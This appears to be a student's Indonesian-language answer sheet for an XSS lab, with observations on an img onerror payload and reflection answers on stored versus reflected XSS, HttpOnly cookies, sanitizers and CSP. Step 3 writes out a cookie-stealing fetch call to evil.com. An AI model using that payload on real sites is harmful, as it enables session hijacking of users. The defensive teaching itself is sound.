Langkah 1
Muncul tulisan Hacker

Langkah 2
Payload tersebut tetap bekerja karena atribut onerror pada tag img adalah event handler JavaScript yang akan dieksekusi browser ketika gambar gagal dimuat, sehingga kode alert() dijalankan meskipun tanpa tag script, dan ini terjadi karena browser tetap mengeksekusi JavaScript dari atribut event inline sebagai bagian dari DOM.

Langkah 3
Jika alert() diganti dengan fetch('https://evil.com?cookie=' + document.cookie), maka browser akan mengirim permintaan HTTP ke server attacker sambil menyertakan nilai cookie sebagai parameter URL sehingga attacker dapat mencuri session pengguna (session hijacking) tanpa disadari korban, yang merupakan contoh serangan XSS-based cookie exfiltration.

Langkah 4 
Backround Berubah warna

Langkah 5 
Tidak terjadi apa apa

langkah 6
Versi secure tidak rentan terhadap XSS karena menggunakan textContent yang memperlakukan input pengguna sebagai teks biasa (plain text) sehingga karakter HTML seperti <, >, atau atribut JavaScript tidak diparse dan tidak dieksekusi oleh browser, sedangkan versi vulnerable memakai innerHTML yang membuat browser menafsirkan input sebagai kode HTML/DOM, sehingga tag atau event berbahaya misalnya script atau onerror dapat dijalankan sebagai JavaScript.

Pertanyaan Refleksi
1. Mengapa img onerror bisa menjalankan JavaScript?
Karena atribut onerror adalah event handler bawaan HTML yang mengeksekusi kode JavaScript ketika gambar gagal dimuat, sehingga script tetap berjalan tanpa perlu tag script.

2. Apa perbedaan antara Stored XSS dan Reflected XSS dari perspektif attacker?
Stored XSS menyimpan payload di server sehingga otomatis menyerang banyak korban setiap halaman dibuka, sedangkan Reflected XSS membutuhkan korban mengklik link berbahaya karena payload hanya dipantulkan melalui request.

3. Mengapa HttpOnly cookie penting dalam konteks XSS?
HttpOnly mencegah JavaScript mengakses cookie melalui document.cookie, sehingga meskipun terjadi XSS attacker tidak dapat mencuri session pengguna.

4. Jika kamu perlu menampilkan rich text (dengan formatting), bagaimana caranya agar tetap aman?
Gunakan HTML sanitizer/whitelist (misalnya DOMPurify) untuk membersihkan tag dan atribut berbahaya sebelum dirender sehingga hanya elemen aman yang diperbolehkan.

5. Apa kegunaan Content Security Policy (CSP) header?
CSP membatasi sumber dan eksekusi script/resource sehingga dapat mencegah atau memitigasi XSS dengan memblokir inline script dan konten dari domain yang tidak tepercaya.